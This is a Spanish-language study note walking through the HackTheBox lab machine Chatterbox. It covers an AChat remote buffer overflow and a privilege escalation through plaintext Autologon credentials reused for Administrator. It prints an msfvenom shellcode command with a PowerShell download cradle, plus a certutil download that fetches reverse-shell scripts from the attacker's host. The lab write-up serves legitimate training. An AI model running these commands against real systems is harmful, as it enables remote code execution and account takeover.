---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Chatterbox"
formato: máquina
leido: 
aliases:
  - HTB Chatterbox
  - Chatterbox
tags:
  - dominio/post-explotacion
  - plataforma/windows
---

# @htb-chatterbox

## De qué va

Máquina **Chatterbox** de HackTheBox (Windows, Media, retirada). Cadena **servicio → SYSTEM**: un **buffer overflow remoto en AChat** da foothold, y el privesc sale de **credenciales de Autologon en texto plano en el registro** que están **reusadas** para `Administrator`.

## Cadena en una línea

`nmap` → `:9255/9256` **AChat** → **BOF remoto** (Exploit-DB 36025, shellcode `msfvenom` + download cradle de PowerShell) → reverse shell como `alfred` → **PowerUp** encuentra credenciales de **Autologon** (`winlogon`) en claro → esa pass está **reusada** en `Administrator` → `Start-Process -Credential` corre una segunda shell como admin → `nt authority\system`.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[Escaneo - identificación de servicio y versión]]
>
> 1. `nmap -p- --min-rate 1000 -sV` → 135/139/445 (SMB), RPC dinámico, y lo distinto: **9255 (http AChat) y 9256 (AChat)**.
> 2. AChat no es un servicio estándar de Windows → objetivo principal.

^recon

## Foothold — buffer overflow en AChat

> **Técnica:** [[Payload generado con msfvenom]] · [[msfvenom - matriz de referencia]] · [[Traer herramientas al objetivo]] · [[Shell - conexión reversa]]
>
> 1. AChat 0.150 beta 7 es vulnerable a un **remote buffer overflow** (PoC `36025.py` de Exploit-DB, que es una plantilla: hay que generar shellcode propio).
> 2. El shellcode no lleva la shell entera sino un **download cradle**: descarga y ejecuta mi `rev_shell.ps1`. Hay que evitar un charset grande (codificación `unicode_mixed`):
>    ```bash
>    msfvenom -a x86 --platform Windows -p windows/exec \
>      CMD="powershell \"IEX(New-Object Net.WebClient).downloadString('http://10.10.14.x/rev_shell.ps1')\"" \
>      -e x86/unicode_mixed -b '\x00\x80\x81...\xff' BufferRegister=EAX -f python
>    ```
> 3. Sirvo el `.ps1` (`python3 -m http.server 80`), pongo listener, ajusto IP/puerto en el PoC y lo lanzo.
> 4. **Confirma:** shell como `alfred`; `user.txt`.

^foothold

## Root — Autologon en el registro + reúso

> **Técnica:** [[Autologon - credenciales en el registro]] · [[Windows - almacenamiento de credenciales]] · [[Reutilización de contraseñas]]
>
> 1. Subo y corro **PowerUp.ps1**; reporta credenciales de **Autologon** guardadas en texto plano en `HKLM\...\Winlogon` (`DefaultUserName` / `DefaultPassword`). La pass es `Welcome1!`.
> 2. La apuesta: esa pass está **reusada** en `Administrator`. Confirmado.
> 3. Como la víctima corre PowerShell v2.0, armo el `PSCredential` a mano y lanzo una shell como admin:
>    ```powershell
>    certutil -urlcache -split -f http://10.10.14.x/admin_shell.ps1 C:\ProgramData\admin_shell.ps1
>    $p = New-Object System.Security.SecureString
>    'Welcome1!'.ToCharArray() | % { $p.AppendChar($_) }
>    $c = New-Object System.Management.Automation.PSCredential("administrator",$p)
>    Start-Process powershell -ArgumentList "-ExecutionPolicy Bypass -File C:\ProgramData\admin_shell.ps1" -Credential $c
>    ```
> 4. **Confirma:** reverse shell como `nt authority\system`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Payload generado con msfvenom]] · [[Windows - almacenamiento de credenciales]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-chatterbox`)
- [ ] Candidato a zettel: **Autologon — credenciales en el registro** — `DefaultPassword` en `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` en claro; store distinto al Credential Manager. Enlace naranja arriba.
- [ ] Candidato a matriz: **enumeración de privesc Windows** (PowerUp / winPEAS) — hoy no hay equivalente Windows de `[[Enumeración de privesc Linux - matriz de referencia]]`.
- [ ] Fuera de scope actual: el **BOF remoto** (exploit dev) no está modelado.

## Notas

El privesc no es un exploit sino **higiene de credenciales rota dos veces**: Autologon guarda la pass en claro, y encima está reusada en una cuenta privilegiada. Detalle transferible: en hosts viejos (PS v2.0) hay que **construir el `PSCredential` a mano** y usar `Start-Process -Credential` para ejecutar como otro usuario, porque no hay `runas /savecred` ni `Invoke-Command` cómodo.
